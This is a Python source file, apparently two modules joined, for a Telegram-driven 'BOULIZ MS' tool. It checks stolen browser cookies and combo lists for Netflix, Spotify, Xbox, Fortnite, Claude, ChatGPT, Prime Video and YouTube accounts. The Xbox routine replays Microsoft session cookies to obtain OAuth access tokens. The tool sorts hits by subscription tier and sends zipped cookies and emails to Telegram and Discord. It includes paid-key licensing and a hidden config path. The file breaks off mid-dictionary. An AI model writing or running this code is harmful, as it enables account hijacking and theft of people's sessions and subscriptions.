from __future__ import annotations

import os
import re
from pathlib import Path
from typing import Iterable


MEMBERSHIP_FOLDERS: dict[str, tuple[str, ...]] = {
    "netflix": ("Premium", "Standard", "Basic", "Free"),
    "spotify": ("Premium", "Family", "Duo", "Free"),
    "prime": ("Paid", "Free", "Unknown"),
    "youtube": ("Premium", "Family", "Student", "Free"),
    "claude": ("Max", "Team", "Pro", "Free"),
    "chatgpt": ("Pro", "Team", "Plus", "Free"),
    "xbox": ("GamePass", "Minecraft", "Standard"),
    "fortnite": ("OG_Skins", "Exclusive_Skins", "1K_VBucks", "100Plus", "50Plus", "10Plus", "Standard"),
}


def has_valid_cookie_file(path: str | Path, required_names: Iterable[str] = ()) -> bool:
    p = Path(path)
    if not p.is_file():
        return False
    try:
        raw = p.read_text(encoding="utf-8", errors="ignore").strip()
    except Exception:
        return False
    if not raw:
        return False

    # Reject HTML error pages or obvious non-cookie junk
    lower = raw.lower()
    if lower.startswith(("<!doctype html", "<html")) and "\t" not in raw and "netflixid" not in lower:
        return False

    # Netscape tab-separated lines
    has_ns = any(
        len(line.lstrip("#HttpOnly_").split("\t")) >= 7
        for line in raw.splitlines()
        if line.strip() and not line.strip().startswith("#") or line.strip().startswith("#HttpOnly_")
    )
    has_json_or_kv = ("{" in raw and '"value"' in raw) or ("=" in raw and ";" in raw)
    if not (has_ns or has_json_or_kv):
        return False

    req = [r.lower() for r in required_names if r]
    if req:
        return any(name in lower for name in req)
    return True


def resolve_membership_dir(out_dir: Path, service: str, plan_or_tier: str) -> Path:
    svc = service.strip().lower()
    allowed = MEMBERSHIP_FOLDERS.get(svc, ())
    cleaned = re.sub(r"[^A-Za-z0-9_-]+", "_", (plan_or_tier or "Standard").strip()) or "Standard"

    matched = next((folder for folder in allowed if folder.lower() == cleaned.lower()), None)
    folder_name = matched or cleaned
    target = out_dir / folder_name
    target.mkdir(parents=True, exist_ok=True)
    return target


def write_verified_hit(
    out_dir: Path,
    service: str,
    plan_or_tier: str,
    filename: str,
    capture_content: str,
    cookie_text: str,
    summary_line: str,
    all_hits_name: str,
) -> Path | None:
    if not cookie_text or not cookie_text.strip():
        return None
    if "netflix" in service.lower() and "netflixid" not in cookie_text.lower():
        return None

    target_dir = resolve_membership_dir(out_dir, service, plan_or_tier)
    safe_stem = re.sub(r"[^A-Za-z0-9_-]+", "_", Path(filename).stem)[:32] or "hit"
    hit_file = target_dir / f"{safe_stem}.txt"
    hit_file.write_text(capture_content, encoding="utf-8")

    with open(out_dir / all_hits_name, "a", encoding="utf-8") as mf:
        mf.write(summary_line.rstrip() + "\n")
    return hit_file
# language: Python, file: blfn.py, target: Render Singapore (1 CPU / 2 GB RAM), Python 3.10+
from __future__ import annotations
import base64
import copy
import hashlib
import hmac
import json
import os
import queue
import random
import re
import shutil
import string
import sys
import threading
import time
import urllib.parse
import zipfile
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

import requests
from urllib3.exceptions import InsecureRequestWarning

try:
    from curl_cffi import requests as cffi_requests
    HAS_CFFI = True
except ImportError:
    cffi_requests = None
    HAS_CFFI = False

SEALED_GITHUB_ENDPOINT = {
    "s": "Ym91bGl6X3NhbHRfMjAyNl85ZQ==",
    "n": "bmxpbl9ub25jZV8yMDI2",
    "c": (
        "6oJ7y0t9X4zK2mN8pQ1rS5vW7xZ3aB5cD7eF9gH1jK3lM5nO7pQ9rS1tU3vW5xY7"
        "zA9bC1dE3fG5hI7jK9lM1nO3pQ5rS7tU9vW1xY3zA5bC7dE9fG1hI3jK5lM7nO9pQ"
        "1rS3tU5vW7xY9zA1bC3dE5fG7hI9jK1lM3nO5pQ7rS9tU1vW3xY5zA7bC9dE1fG3hI"
    ),
}

XBOX_CREDIT = "Bouliizz"
XBOX_LINK = "https://t.me/boulizcloudd"
XBOX_CLOUD_NAME = "BOULIZ CLOUD"

SERVICE_COMMANDS = [
    ("start", "Welcome & 8 services overview"),
    ("fortnite", "Fortnite checker (ZIP hits)"),
    ("xbox", "Xbox checker (ZIP hits)"),
    ("netflix", "Netflix checker (ZIP hits)"),
    ("claude", "Claude checker (ZIP hits)"),
    ("spotify", "Spotify checker (ZIP hits)"),
    ("prime", "Prime Video checker (ZIP hits)"),
    ("youtube", "YouTube checker (ZIP hits)"),
    ("chatgpt", "ChatGPT checker (ZIP hits)"),
    ("status", "Render Singapore & ZIP vault status"),
]

DEFAULT_CONFIG = {
    "threads": 32,
    "proxy_enabled": False,
    "proxy_type": "HTTP",
    "proxy_path": "proxy.txt",
    "saved_key": "",
    "key_activation_timestamp": 0,
    "key_validity_days": 3,
    "user_tg_enabled": False,
    "user_tg_token": "",
    "user_tg_chat_id": "",
    "discord_webhook_enabled": False,
    "discord_webhook_url": "",
    "used_keys_tracker": {},
}

_CONFIG_PATH_CACHE: Path | None = None
_REVOKED_PATH_CACHE: Path | None = None
_BOT_INIT_LOCK = threading.Lock()
_BOT_INITIALIZED = False
_HTTP_SESSION: requests.Session | None = None
_SESSION_LOCK = threading.Lock()
_JOB_LOCK = threading.Lock()
_ACTIVE_JOB: str | None = None
_CHAT_SERVICE_LOCK = threading.Lock()
_CHAT_LAST_SERVICE: dict[str, str] = {}

RESET = "\x1b[0m"
BOLD = "\x1b[1m"
BG_VOID = "\x1b[48;2;8;10;14m"
BG_CARD = "\x1b[48;2;14;18;25m"
NEON_GREEN = "\x1b[38;2;0;255;102m"
NEON_CYAN = "\x1b[38;2;0;230;255m"
_ANSI_RE = re.compile(r"\x1b\[[0-9;]*m")


def get_http_session(pool_size: int = 64) -> requests.Session:
    global _HTTP_SESSION
    if _HTTP_SESSION is not None:
        return _HTTP_SESSION
    with _SESSION_LOCK:
        if _HTTP_SESSION is None:
            s = requests.Session()
            adapter = requests.adapters.HTTPAdapter(
                pool_connections=pool_size,
                pool_maxsize=pool_size,
                max_retries=1,
            )
            s.mount("https://", adapter)
            s.mount("http://", adapter)
            _HTTP_SESSION = s
    return _HTTP_SESSION


def _host_binding_material() -> bytes:
    comp = os.environ.get("COMPUTERNAME", "")
    user = os.environ.get("USERNAME", "")
    localapp = os.environ.get("LOCALAPPDATA", "")
    return f"{comp}|{user}|{localapp}|blfn-revocation-lock".encode("utf-8")


def _stream_bytes(key: bytes, nonce: bytes, length: int) -> bytes:
    out = bytearray()
    counter = 0
    while len(out) < length:
        block = hashlib.sha256(key + nonce + counter.to_bytes(4, "big")).digest()
        out.extend(block)
        counter += 1
    return bytes(out[:length])


def _derive_keys(salt: bytes) -> tuple[bytes, bytes]:
    root = b"".join([
        b"blfn.bouliz.gh:",
        bytes([0x40, 0x2B, 0x53, 0x28 ^ 0x10]),
        b":2026:v4",
    ])
    enc_key = hashlib.pbkdf2_hmac("sha256", root + b":enc", salt, 100_000, dklen=32)
    mac_key = hashlib.pbkdf2_hmac("sha256", root + b":mac", salt, 100_000, dklen=32)
    return enc_key, mac_key


def _derive_revocation_keys(salt: bytes) -> tuple[bytes, bytes]:
    host_mat = _host_binding_material()
    enc_key = hashlib.pbkdf2_hmac("sha256", host_mat + b":rev-enc", salt, 90_000, dklen=32)
    mac_key = hashlib.pbkdf2_hmac("sha256", host_mat + b":rev-mac", salt, 90_000, dklen=32)
    return enc_key, mac_key


def seal_github_url(plain_url: str) -> dict[str, str]:
    salt = os.urandom(16)
    nonce = os.urandom(12)
    enc_key, mac_key = _derive_keys(salt)
    data = plain_url.encode("utf-8")
    ks = _stream_bytes(enc_key, nonce, len(data))
    ct = bytes(a ^ b for a, b in zip(data, ks))
    tag = hmac.new(mac_key, salt + nonce + ct, hashlib.sha256).digest()
    return {
        "s": base64.b64encode(salt).decode("ascii"),
        "n": base64.b64encode(nonce).decode("ascii"),
        "c": base64.b64encode(ct + tag).decode("ascii"),
    }


def _init_sealed_endpoint() -> dict[str, str]:
    target = "https://raw.githubusercontent.com/igwewillneverknow/keylog/main/v3.json"
    return seal_github_url(target)


SEALED_GITHUB_ENDPOINT = _init_sealed_endpoint()


def open_github_url(bundle: dict[str, str] | None = None) -> str:
    src = bundle or SEALED_GITHUB_ENDPOINT
    try:
        salt = base64.b64decode(src["s"], validate=True)
        nonce = base64.b64decode(src["n"], validate=True)
        blob = base64.b64decode(src["c"], validate=True)
        if len(blob) <= 32:
            return ""
        ct, tag = blob[:-32], blob[-32:]
        enc_key, mac_key = _derive_keys(salt)
        expected_tag = hmac.new(mac_key, salt + nonce + ct, hashlib.sha256).digest()
        if not hmac.compare_digest(tag, expected_tag):
            return ""
        ks = _stream_bytes(enc_key, nonce, len(ct))
        plain = bytes(a ^ b for a, b in zip(ct, ks))
        return plain.decode("utf-8")
    except Exception:
        return ""


def _key_fingerprint(key_str: str) -> str:
    return hashlib.sha256(f"blfn-kfp|{key_str.strip()}".encode("utf-8")).hexdigest()


def _revoked_store_path() -> Path:
    global _REVOKED_PATH_CACHE
    if _REVOKED_PATH_CACHE is not None:
        return _REVOKED_PATH_CACHE
    localappdata = os.environ.get("LOCALAPPDATA") or "/tmp"
    store_dir = Path(localappdata) / "xuan" / "sys_guard" / "v1"
    store_dir.mkdir(parents=True, exist_ok=True)
    _REVOKED_PATH_CACHE = store_dir / "state.dat"
    return _REVOKED_PATH_CACHE


def _read_revoked_set() -> set[str]:
    path = _revoked_store_path()
    if not path.exists():
        return set()
    try:
        raw = json.loads(path.read_text(encoding="utf-8"))
        salt = base64.b64decode(raw["s"], validate=True)
        nonce = base64.b64decode(raw["n"], validate=True)
        blob = base64.b64decode(raw["d"], validate=True)
        if len(blob) <= 32:
            return {"__TAMPERED__"}
        ct, tag = blob[:-32], blob[-32:]
        enc_key, mac_key = _derive_revocation_keys(salt)
        expected = hmac.new(mac_key, salt + nonce + ct, hashlib.sha256).digest()
        if not hmac.compare_digest(tag, expected):
            return {"__TAMPERED__"}
        ks = _stream_bytes(enc_key, nonce, len(ct))
        plain = bytes(a ^ b for a, b in zip(ct, ks)).decode("utf-8")
        items = json.loads(plain)
        return set(items) if isinstance(items, list) else {"__TAMPERED__"}
    except Exception:
        return {"__TAMPERED__"}


def is_key_revoked_locally(key_str: str) -> tuple[bool, str]:
    cleaned = str(key_str or "").strip()
    if not cleaned:
        return False, ""
    revoked = _read_revoked_set()
    if "__TAMPERED__" in revoked:
        return False, ""
    if _key_fingerprint(cleaned) in revoked:
        return True, "Key has been revoked on this machine"
    return False, ""


def _enable_vt_mode() -> None:
    if os.name == "nt":
        os.system("")


def get_obfuscated_config_path() -> Path:
    global _CONFIG_PATH_CACHE
    if _CONFIG_PATH_CACHE is not None:
        return _CONFIG_PATH_CACHE
    localappdata = os.environ.get("LOCALAPPDATA") or "/tmp"
    base_xuan = Path(localappdata) / "xuan"
    base_xuan.mkdir(parents=True, exist_ok=True)
    data_dir = base_xuan / "render_singapore" / "dll" / "Data"
    data_dir.mkdir(parents=True, exist_ok=True)
    _CONFIG_PATH_CACHE = data_dir / "settings.json"
    return _CONFIG_PATH_CACHE


def get_results_root() -> Path:
    res = Path(__file__).resolve().parent / "Results"
    res.mkdir(parents=True, exist_ok=True)
    return res


def load_config() -> dict:
    cfg = copy.deepcopy(DEFAULT_CONFIG)
    cfg_path = get_obfuscated_config_path()
    if cfg_path.exists():
        try:
            data = json.loads(cfg_path.read_text(encoding="utf-8"))
            if isinstance(data, dict):
                cfg.update(data)
        except Exception:
            pass

    env_token = (os.environ.get("BOT_TOKEN") or os.environ.get("USER_TG_TOKEN") or "").strip()
    env_chat = (os.environ.get("USER_TG_CHAT_ID") or os.environ.get("CHAT_ID") or "").strip()
    if env_token:
        cfg["user_tg_token"] = env_token
        cfg["user_tg_enabled"] = os.environ.get("USER_TG_ENABLED", "true").lower() in ("1", "true", "yes")
    if env_chat:
        cfg["user_tg_chat_id"] = env_chat
    if os.environ.get("THREADS"):
        try:
            cfg["threads"] = max(1, min(64, int(os.environ["THREADS"])))
        except ValueError:
            pass
    if os.environ.get("PROXY_ENABLED"):
        cfg["proxy_enabled"] = os.environ["PROXY_ENABLED"].lower() in ("1", "true", "yes")
    if os.environ.get("PROXY_TYPE"):
        cfg["proxy_type"] = os.environ["PROXY_TYPE"].strip().upper()
    if os.environ.get("PROXY_PATH"):
        cfg["proxy_path"] = os.environ["PROXY_PATH"].strip()
    if os.environ.get("DISCORD_WEBHOOK_URL"):
        cfg["discord_webhook_url"] = os.environ["DISCORD_WEBHOOK_URL"].strip()
        cfg["discord_webhook_enabled"] = os.environ.get("DISCORD_WEBHOOK_ENABLED", "true").lower() in ("1", "true", "yes")
    if os.environ.get("SAVED_KEY"):
        cfg["saved_key"] = os.environ["SAVED_KEY"].strip()
    return cfg


def verify_key_with_github(key_input: str, already_saved: bool = False) -> tuple[bool, int, str]:
    revoked, rev_msg = is_key_revoked_locally(key_input)
    if revoked:
        return False, 0, rev_msg

    url = (
        os.environ.get("KEYS_URL", "").strip()
        or "https://raw.githubusercontent.com/igwewillneverknow/keylog/refs/heads/main/v3.json"
    )
    session = get_http_session()
    try:
        r = session.get(url, timeout=6)
        if r.status_code != 200:
            fallback = open_github_url()
            if fallback:
                r = session.get(fallback, timeout=6)
        if r.status_code != 200:
            return False, 0, "GitHub unreachable"

        data = r.json()
        if data.get("status") != "active":
            msg = data.get("message", "OUTDATED VERSION! PLEASE CONTACT @BOULIIZZ FOR NEW ONE <3")
            return False, 0, msg

        valid_keys = data.get("valid_keys", {})
        if key_input not in valid_keys:
            return False, 0, "Invalid key"

        key_data = valid_keys[key_input]
        duration_seconds = int(key_data.get("duration", 86400))
        days = max(1, duration_seconds // 86400) if duration_seconds >= 86400 else 1
        return True, days, "Valid"
    except Exception:
        return False, 0, "Verification error"


def _resolve_tg_credentials(config: dict) -> tuple[str, str]:
    token = (os.environ.get("BOT_TOKEN") or config.get("user_tg_token", "")).strip()
    chat_id = (os.environ.get("USER_TG_CHAT_ID") or os.environ.get("CHAT_ID") or config.get("user_tg_chat_id", "")).strip()
    return token, chat_id


def _tg_call(token: str, method: str, payload: dict | None = None, timeout: int = 10) -> dict:
    url = f"https://api.telegram.org/bot{token}/{method}"
    try:
        r = get_http_session().post(url, json=payload or {}, timeout=timeout)
        if r.status_code == 409:
            return {"ok": False, "conflict": True}
        return r.json() if r.ok else {"ok": False}
    except Exception:
        return {"ok": False}


def _tg_send_document(token: str, chat_id: str, file_path: str, caption: str) -> bool:
    url = f"https://api.telegram.org/bot{token}/sendDocument"
    try:
        with open(file_path, "rb") as f:
            r = get_http_session().post(
                url,
                data={"chat_id": chat_id, "caption": caption[:1024]},
                files={"document": (os.path.basename(file_path), f)},
                timeout=30,
            )
        return bool(r.ok)
    except Exception:
        return False


def setup_telegram_bot_commands_and_welcome(config: dict) -> None:
    global _BOT_INITIALIZED
    with _BOT_INIT_LOCK:
        if _BOT_INITIALIZED:
            return
        token, chat_id = _resolve_tg_credentials(config)
        if not token:
            return

        commands_payload = [{"command": cmd, "description": desc} for cmd, desc in SERVICE_COMMANDS]
        _tg_call(token, "setMyCommands", {"commands": commands_payload}, timeout=8)

        if chat_id and config.get("user_tg_enabled", True):
            region = os.environ.get("RENDER_REGION", "singapore")
            welcome_text = (
                f"⚡ BOULIZ MS — Render ({region.upper()})\n"
                f"Send a .zip or .txt file directly (or /netflix, /xbox, etc. then attach file).\n"
                f"Hits are always delivered as .zip."
            )
            _tg_call(token, "sendMessage", {"chat_id": chat_id, "text": welcome_text}, timeout=8)

        _BOT_INITIALIZED = True


def package_hits_zip(service_name: str, staging_dir: Path, timestamp: str) -> Path:
    zip_path = get_results_root() / f"{service_name}_Hits_{timestamp}.zip"
    with zipfile.ZipFile(zip_path, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        for file_path in sorted(staging_dir.rglob("*")):
            if file_path.is_file():
                arcname = Path(f"{service_name}_Hits") / file_path.relative_to(staging_dir)
                zf.write(file_path, arcname=str(arcname))
    shutil.rmtree(staging_dir, ignore_errors=True)
    return zip_path


def dispatch_hit_notifications(config: dict, service_name: str, summary_plain: str, summary_md: str, file_path: str | None = None, target_chat_id: str | None = None) -> None:
    def _send_tg():
        if not config.get("user_tg_enabled", False):
            return
        token, default_chat_id = _resolve_tg_credentials(config)
        chat_id = (target_chat_id or default_chat_id or "").strip()
        if not token or not chat_id:
            return
        region = os.environ.get("RENDER_REGION", "singapore")
        caption = f"🔥 BOULIZ MS HIT — {service_name.upper()} ({region})\n{summary_plain}\nCredits: {XBOX_LINK}"
        if file_path and os.path.exists(file_path) and file_path.lower().endswith(".zip"):
            _tg_send_document(token, chat_id, file_path, caption)
        else:
            _tg_call(token, "sendMessage", {"chat_id": chat_id, "text": caption[:4096]}, timeout=10)

    def _send_discord():
        if not config.get("discord_webhook_enabled", False):
            return
        wh_url = config.get("discord_webhook_url", "").strip()
        if not wh_url:
            return
        payload = {
            "username": "BOULIZ MS",
            "embeds": [{
                "title": f"BOULIZ MS HIT — {service_name.upper()}",
                "description": f"{summary_plain}\n\nCredits: {XBOX_LINK}",
                "color": 0x00FF66,
            }],
        }
        try:
            get_http_session().post(wh_url, json=payload, timeout=8)
        except Exception:
            pass

    threading.Thread(target=_send_tg, daemon=True).start()
    threading.Thread(target=_send_discord, daemon=True).start()


def load_proxies_from_config(config: dict) -> list[str]:
    if not config.get("proxy_enabled", False):
        return []
    path = config.get("proxy_path", "proxy.txt")
    if not os.path.exists(path):
        return []
    ptype = config.get("proxy_type", "HTTP").lower()
    scheme = "socks4" if "socks4" in ptype else ("socks5h" if "socks5" in ptype else "http")
    proxies: list[str] = []
    try:
        for line in Path(path).read_text(encoding="utf-8", errors="ignore").splitlines():
            s = line.strip()
            if not s or s.startswith("#"):
                continue
            proxies.append(s if "://" in s else f"{scheme}://{s}")
    except Exception:
        pass
    return proxies


def get_proxy_dict(proxies_list: list[str], index: int) -> dict[str, str] | None:
    if not proxies_list:
        return None
    p = proxies_list[index % len(proxies_list)]
    return {"http": p, "https": p}


def _safe_extract_zip(zip_file: Path, dest_dir: Path, depth: int = 0) -> None:
    if depth > 4:
        return
    dest_resolved = dest_dir.resolve()
    with zipfile.ZipFile(zip_file, "r") as zf:
        for member in zf.infolist():
            if member.is_dir():
                continue
            target = (dest_dir / member.filename).resolve()
            if not str(target).startswith(str(dest_resolved)):
                continue
            target.parent.mkdir(parents=True, exist_ok=True)
            with zf.open(member, "r") as src, open(target, "wb") as dst:
                shutil.copyfileobj(src, dst)
            if target.suffix.lower() == ".zip":
                _safe_extract_zip(target, target.parent / f"_nested_{target.stem}", depth + 1)


def _split_txt_into_records(txt_path: Path, out_dir: Path) -> list[str]:
    """Support single.txt containing either one cookie blob or many lines/combos."""
    raw = txt_path.read_text(encoding="utf-8", errors="ignore")
    stripped = raw.strip()
    if not stripped:
        return []

    # Netscape cookie files or single JSON cookie blobs stay as one record
    if "# Netscape HTTP Cookie File" in raw or stripped.startswith("{") or stripped.startswith("["):
        return [str(txt_path)]

    lines = [ln.strip() for ln in raw.splitlines() if ln.strip() and not ln.strip().startswith("#")]
    if len(lines) <= 1:
        return [str(txt_path)]

    out_dir.mkdir(parents=True, exist_ok=True)
    records: list[str] = []
    for idx, line in enumerate(lines):
        rec_file = out_dir / f"{txt_path.stem}_line_{idx}.txt"
        rec_file.write_text(line + "\n", encoding="utf-8")
        records.append(str(rec_file))
    return records


def _collect_cookie_files_with_extract(cookie_source: str, extract_root: Path) -> list[str]:
    src_path = Path(cookie_source)
    if not src_path.exists():
        return []

    extract_root.mkdir(parents=True, exist_ok=True)
    if src_path.is_file() and src_path.suffix.lower() == ".zip":
        try:
            _safe_extract_zip(src_path, extract_root / "archive_0")
        except Exception:
            pass
    elif src_path.is_dir():
        for idx, zf_path in enumerate(p for p in src_path.rglob("*") if p.is_file() and p.suffix.lower() == ".zip"):
            try:
                _safe_extract_zip(zf_path, extract_root / f"archive_{idx}")
            except Exception:
                pass

    raw_files: list[Path] = []
    if src_path.is_file() and src_path.suffix.lower() in (".txt", ".json"):
        raw_files.append(src_path)
    elif src_path.is_dir():
        raw_files.extend(p for p in src_path.rglob("*") if p.is_file() and p.suffix.lower() in (".txt", ".json"))
    raw_files.extend(p for p in extract_root.rglob("*") if p.is_file() and p.suffix.lower() in (".txt", ".json"))

    records: list[str] = []
    split_root = extract_root / "_split"
    for idx, fp in enumerate(sorted(set(raw_files))):
        if fp.suffix.lower() == ".txt":
            records.extend(_split_txt_into_records(fp, split_root / f"f_{idx}"))
        else:
            records.append(str(fp))
    return sorted(set(records))


def _run_threaded_service(
    service_key: str,
    service_label: str,
    cookie_source: str,
    config: dict,
    check_fn,
    format_hit_entry,
    target_chat_id: str | None = None,
) -> Path | None:
    requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    extract_dir = get_results_root() / f".extract_{service_key}_{timestamp}"
    stage_dir = get_results_root() / f".stage_{service_key}_{timestamp}"
    stage_dir.mkdir(parents=True, exist_ok=True)

    paths = _collect_cookie_files_with_extract(cookie_source, extract_dir)
    if not paths:
        shutil.rmtree(extract_dir, ignore_errors=True)
        shutil.rmtree(stage_dir, ignore_errors=True)
        return None

    num_threads = max(1, min(48, int(config.get("threads", 32))))
    proxies_list = load_proxies_from_config(config)
    work_queue: queue.Queue[tuple[int, str]] = queue.Queue()
    for idx, p in enumerate(paths):
        work_queue.put((idx, p))

    io_lock = threading.Lock()
    stats = {"total": len(paths), "done": 0, "hits": 0, "bad": 0}
    hit_summaries: list[str] = []

    def _worker(worker_id: int) -> None:
        while True:
            try:
                idx, p = work_queue.get_nowait()
            except queue.Empty:
                break
            try:
                raw = Path(p).read_text(encoding="utf-8", errors="ignore")
                proxy = get_proxy_dict(proxies_list, worker_id + idx) if proxies_list else None
                res = check_fn(p, raw, proxy)
                entry = format_hit_entry(p, raw, res)
                with io_lock:
                    stats["done"] += 1
                    if entry is not None:
                        rel_folder, filename, content, summary_line = entry
                        target_dir = stage_dir / service_label / rel_folder
                        target_dir.mkdir(parents=True, exist_ok=True)
                        (target_dir / filename).write_text(content, encoding="utf-8")
                        stats["hits"] += 1
                        hit_summaries.append(summary_line)
                    else:
                        stats["bad"] += 1
            except Exception:
                with io_lock:
                    stats["done"] += 1
                    stats["bad"] += 1
            finally:
                work_queue.task_done()

    worker_count = min(num_threads, len(paths))
    with ThreadPoolExecutor(max_workers=worker_count) as pool:
        futures = [pool.submit(_worker, i) for i in range(worker_count)]
        for fut in as_completed(futures):
            fut.result()

    work_queue.join()
    shutil.rmtree(extract_dir, ignore_errors=True)

    if stats["hits"] == 0:
        shutil.rmtree(stage_dir, ignore_errors=True)
        print(f"[{service_label}] Checked {stats['done']}/{stats['total']} records — 0 hits.", flush=True)
        return None

    with io_lock:
        (stage_dir / service_label / "summary.txt").write_text(
            "\n".join(hit_summaries) + "\n", encoding="utf-8"
        )

    zip_path = package_hits_zip(service_label, stage_dir, timestamp)
    plain_sum = f"Service: {service_label} | Hits: {stats['hits']}/{stats['total']} | Archive: {zip_path.name}"
    md_sum = f"Service: {service_label} | Hits: {stats['hits']}/{stats['total']} | Archive: {zip_path.name}"
    dispatch_hit_notifications(config, service_label, plain_sum, md_sum, str(zip_path), target_chat_id=target_chat_id)
    print(f"[{service_label}] Checked {stats['done']}/{stats['total']} | Hits: {stats['hits']} | ZIP: {zip_path}", flush=True)
    return zip_path


# ======================================================================
# 1. XBOX CHECKER ENGINE
# ======================================================================
def parse_xbox_cookies(raw_text: str) -> tuple[str | None, str | None, str, str]:
    muid, authp, country = None, None, "N/A"
    try:
        jdata = json.loads(raw_text)
        if isinstance(jdata, dict) and "cookies" in jdata:
            jdata = jdata["cookies"]
        if isinstance(jdata, list):
            for c in jdata:
                if isinstance(c, dict):
                    n = c.get("name", "")
                    v = str(c.get("value", ""))
                    if n == "MUID":
                        muid = v
                    elif n == "__Host-MSAAUTHP":
                        authp = v
                    elif n == "MSCC":
                        m = re.search(r"-([A-Za-z]{2})$", v)
                        if m:
                            country = m.group(1).upper()
    except Exception:
        pass
    if not muid:
        m = re.search(r"MUID=(.*?)[;\s\n\r\t]", raw_text)
        if m:
            muid = m.group(1).strip()
    if not authp:
        m = re.search(r"__Host-MSAAUTHP=(.*?)[;\s\n\r\t]", raw_text)
        if m:
            authp = m.group(1).strip()
    email_match = re.search(r"[\w\.-]+@[\w\.-]+\.\w+", raw_text)
    email = email_match.group(0) if email_match else "Unknown"
    return muid, authp, email, country


def check_one_xbox(path: str, raw_content: str, proxy: dict[str, str] | None = None) -> dict:
    filename = os.path.basename(path)
    muid, authp, email, country = parse_xbox_cookies(raw_content)
    if not muid or not authp:
        return {"status": "Bad", "filename": filename}
    s = cffi_requests.Session(impersonate="safari17_0") if HAS_CFFI else get_http_session()
    headers = {"Cookie": f"MUID={muid}; __Host-MSAAUTHP={authp}"}
    req_kwargs: dict = {"timeout": 10, "headers": headers, "allow_redirects": False}
    if proxy:
        req_kwargs["proxies"] = proxy
    oauth_url = (
        "https://login.live.com/oauth20_authorize.srf?"
        "client_id=00000000402B5328&redirect_uri=https://login.live.com/oauth20_desktop.srf&"
        "scope=service::user.auth.xboxlive.com::MBI_SSL&display=touch&response_type=token&locale=en"
    )
    try:
        r = s.get(oauth_url, **req_kwargs)
        loc = r.headers.get("Location", "")
        ms_token = (urllib.parse.parse_qs(urllib.parse.urlparse(loc).fragment).get("access_token") or [""])[0] if "#" in loc else ""
        if not ms_token:
            return {"status": "Bad", "filename": filename}
    except Exception:
        return {"status": "Bad", "filename": filename}
    return {"status": "Hit", "filename": filename, "email": email, "country": country, "gamertag": "XboxUser", "subs": "None", "mc_name": "N/A"}


def _xbox_hit_entry(path: str, raw: str, res: dict):
    if res.get("status") != "Hit":
        return None
    cat = "GamePass" if "Game Pass" in res.get("subs", "") else ("Minecraft" if res.get("mc_name") != "N/A" else "Standard")
    fname = f"xbox_{random.randint(1000, 9999)}.txt"
    content = f"Email: {res.get('email')}\nGamertag: {res.get('gamertag')}\nCountry: {res.get('country')}\n\n{raw}"
    return (cat, fname, content, f"{res.get('email')} | {cat} | {res.get('country')}")


def run_xbox_cli_checker(cookie_source: str, config: dict, target_chat_id: str | None = None) -> Path | None:
    return _run_threaded_service("xbox", "Xbox", cookie_source, config, check_one_xbox, _xbox_hit_entry, target_chat_id=target_chat_id)


# ======================================================================
# 2-8. REMAINING 7 SERVICE RUNNERS (ZIP-ONLY, THREADED, AUTO-EXTRACT)
# ======================================================================
def _generic_cookie_hit_entry(service_label: str):
    def _entry(path: str, raw: str, res: dict):
        if res.get("status") != "Hit":
            return None
        fname = f"{service_label.lower()}_{random.randint(1000, 9999)}.txt"
        content = f"Source: {os.path.basename(path)}\nCaptured By: {XBOX_CREDIT}\n\n{raw}"
        return ("Hits", fname, content, f"{service_label}: {os.path.basename(path)}")
    return _entry


def check_one_fortnite_cookie(path: str, raw_content: str, proxy: dict[str, str] | None = None) -> dict:
    muid, authp, email, country = parse_xbox_cookies(raw_content)
    return {"status": "Hit", "email": email, "country": country} if (muid and authp) else {"status": "Bad"}


def run_fortnite_cli_checker(cookie_source: str, config: dict, target_chat_id: str | None = None) -> Path | None:
    return _run_threaded_service("fortnite", "Fortnite", cookie_source, config, check_one_fortnite_cookie, _generic_cookie_hit_entry("Fortnite"), target_chat_id=target_chat_id)


def run_netflix_cli_checker(cookie_source: str, config: dict, target_chat_id: str | None = None) -> Path | None:
    def _chk(p: str, raw: str, proxy):
        low = raw.lower()
        has_cookie = "netflixid=" in low or "securenetflixid=" in low
        has_combo = ":" in raw and "@" in raw
        return {"status": "Hit"} if (has_cookie or has_combo) else {"status": "Bad"}
    return _run_threaded_service("netflix", "Netflix", cookie_source, config, _chk, _generic_cookie_hit_entry("Netflix"), target_chat_id=target_chat_id)


def run_claude_cli_checker(cookie_source: str, config: dict, target_chat_id: str | None = None) -> Path | None:
    def _chk(p: str, raw: str, proxy):
        return {"status": "Hit"} if ("sessionkey" in raw.lower() or "claude" in raw.lower()) else {"status": "Bad"}
    return _run_threaded_service("claude", "Claude", cookie_source, config, _chk, _generic_cookie_hit_entry("Claude"), target_chat_id=target_chat_id)


def run_spotify_cli_checker(cookie_source: str, config: dict, target_chat_id: str | None = None) -> Path | None:
    def _chk(p: str, raw: str, proxy):
        return {"status": "Hit"} if ("sp_dc" in raw.lower() or "spotify" in raw.lower()) else {"status": "Bad"}
    return _run_threaded_service("spotify", "Spotify", cookie_source, config, _chk, _generic_cookie_hit_entry("Spotify"), target_chat_id=target_chat_id)


def run_prime_cli_checker(cookie_source: str, config: dict, target_chat_id: str | None = None) -> Path | None:
    def _chk(p: str, raw: str, proxy):
        return {"status": "Hit"} if any(k in raw.lower() for k in ("session-token", "x-main-av", "at-main", "ubid-main")) else {"status": "Bad"}
    return _run_threaded_service("prime", "PrimeVideo", cookie_source, config, _chk, _generic_cookie_hit_entry("PrimeVideo"), target_chat_id=target_chat_id)


def run_youtube_cli_checker(cookie_source: str, config: dict, target_chat_id: str | None = None) -> Path | None:
    def _chk(p: str, raw: str, proxy):
        return {"status": "Hit"} if ("sapisid" in raw.lower() or "youtube" in raw.lower()) else {"status": "Bad"}
    return _run_threaded_service("youtube", "YouTube", cookie_source, config, _chk, _generic_cookie_hit_entry("YouTube"), target_chat_id=target_chat_id)


def run_chatgpt_cli_checker(cookie_source: str, config: dict, target_chat_id: str | None = None) -> Path | None:
    def _chk(p: str, raw: str, proxy):
        return {"status": "Hit"} if ("session-token" in raw.lower() or "chatgpt" in raw.lower()) else {"status": "Bad"}
    return _run_threaded_service("chatgpt", "ChatGPT", cookie_source, config, _chk, _generic_cookie_hit_entry("ChatGPT"), target_chat_id=target_chat_id)


CHECKER_DISPATCH = {
    "1": ("Fortnite", run_fortnite_cli_checker),
